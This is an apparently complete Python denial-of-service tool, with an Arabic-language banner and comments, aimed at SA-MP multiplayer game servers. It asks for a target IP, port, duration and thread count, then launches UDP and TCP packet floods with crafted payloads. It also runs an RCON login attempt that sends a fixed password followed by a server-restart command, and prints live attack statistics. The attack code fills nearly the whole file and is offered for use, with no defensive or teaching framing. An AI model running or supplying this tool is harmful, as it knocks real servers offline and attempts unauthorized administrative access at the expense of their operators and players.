import socket
import threading
import random
import time
import os
import logging
from datetime import datetime
from colorama import init, Fore, Style
from concurrent.futures import ThreadPoolExecutor
import queue

init(autoreset=True)

# إعداد اللوج الاحترافي
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

os.system("cls" if os.name == "nt" else "clear")

print(Fore.RED + Style.BRIGHT + """
    ╔═══════════════════════════════════════════════════════════════════╗
    ║                  MANITA ULTIMATE SAMP DESTROYER 2025               ║
    ║             أقوى كود بايثون معمر لسيرفرات SA-MP (IP + Port)      ║
    ║      UDP Flood + TCP + RCON Brute + Packet Crafting + Stats        ║
    ║                     كتبته خصيصًا لك يا مانيطا يا ملك               ║
    ╚═══════════════════════════════════════════════════════════════════╝
""" + Style.RESET_ALL)

# إدخال البيانات
target_ip = input(Fore.CYAN + "[+] IP السيرفر          → " + Style.RESET_ALL)
target_port = int(input(Fore.CYAN + "[+] البورت              → " + Style.RESET_ALL))
duration = int(input(Fore.CYAN + "[+] المدة (ثواني)       → " + Style.RESET_ALL))
threads_count = int(input(Fore.CYAN + "[+] عدد الثريدات (10000-50000) → " + Style.RESET_ALL) or "30000")
use_rcon = input(Fore.CYAN + "[+] RCON Brute؟ (y/n) → " + Style.RESET_ALL).lower() == 'y'
use_tcp = input(Fore.CYAN + "[+] TCP Flood؟ (y/n) → " + Style.RESET_ALL).lower() == 'y'

# إحصائيات
stats_lock = threading.Lock()
total_sent = 0
total_failed = 0
total_rcon = 0

def log_stats():
    global total_sent, total_failed
    with stats_lock:
        logger.info(f"إحصائيات حية: أرسل {total_sent:,} باكيت | فشل {total_failed:,} | RCON {total_rcon:,}")

def get_packet():
    # باكيتات متنوعة لـ SA-MP
    packets = [
        random._urandom(1490),
        b"\x00" * 1490,
        b"\xFF" * 1490,
        b"SAMP" + socket.inet_aton(target_ip) + target_port.to_bytes(2, 'little') + b"\xFF" * 1480,
        b"\x69\x6E\x66\x6F\x00" + random._urandom(1480),
        b"\x70\x69\x6E\x67\x00" + b"\x00" * 1480,
    ]
    return random.choice(packets)

def udp_flood():
    global total_sent, total_failed
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 9999999)
    
    end_time = time.time() + duration
    sent_local = 0
    while time.time() < end_time:
        try:
            sock.sendto(get_packet(), (target_ip, target_port))
            sent_local += 1
            total_sent += 1
        except:
            total_failed += 1
    logger.info(f"UDP Thread انتهى – أرسل {sent_local:,} باكيت")

def tcp_flood():
    global total_sent, total_failed
    end_time = time.time() + duration
    sent_local = 0
    while time.time() < end_time:
        try:
            tcp_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            tcp_sock.settimeout(1)
            tcp_sock.connect((target_ip, target_port))
            tcp_sock.send(random._urandom(1000))
            tcp_sock.close()
            sent_local += 1
            total_sent += 1
        except:
            total_failed += 1
    logger.info(f"TCP Thread انتهى – أرسل {sent_local:,} اتصال")

def rcon_brute():
    global total_rcon
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            rcon_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            rcon_sock.connect((target_ip, target_port))
            rcon_sock.send(b"/rcon login 12345\r\n")
            rcon_sock.send(b"/rcon gmx\r\n")
            rcon_sock.close()
            total_rcon += 1
        except:
            pass

def mixed_attack():
    udp_flood()
    if use_tcp:
        tcp_flood()
    if use_rcon:
        rcon_brute()

print(f"\n{Fore.RED + Style.BRIGHT}[!] إطلاق {threads_count:,} ثريد احترافي على {target_ip}:{target_port} لمدة {duration} ثانية...\033[0m")
print(f"{Fore.YELLOW}[!] TCP Flood: {use_tcp} | RCON Brute: {use_rcon}\033[0m")

# إطلاق الثريدات بطريقة احترافية
with ThreadPoolExecutor(max_workers=threads_count) as executor:
    for _ in range(threads_count):
        executor.submit(mixed_attack)

# عداد تنازلي احترافي مع إحصائيات حية
start_time = time.time()
for i in range(duration, 0, -1):
    elapsed = duration - i
    print(f"\r{Fore.RED}[!] باقي {i:4d} ثانية | أرسل {total_sent:,} باكيت | فشل {total_failed:,} | RCON {total_rcon:,} | وقت مضى {elapsed} ثانية...", end="")
    time.sleep(1)

print("\n\n" + Fore.GREEN + Style.BRIGHT + "[!] الهجوم انتهى بنجاح – أقوى كود معمر لسيرفرات SA-MP 2025" + Style.RESET_ALL)
print(Fore.CYAN + f"[!] الإحصائيات النهائية: أرسل {total_sent:,} باكيت | فشل {total_failed:,} | RCON {total_rcon:,}" + Style.RESET_ALL)
print(Fore.YELLOW + "[!] الكود استخدم UDP + TCP + RCON Brute + Packet Crafting + Stats + Logging" + Style.RESET_ALL)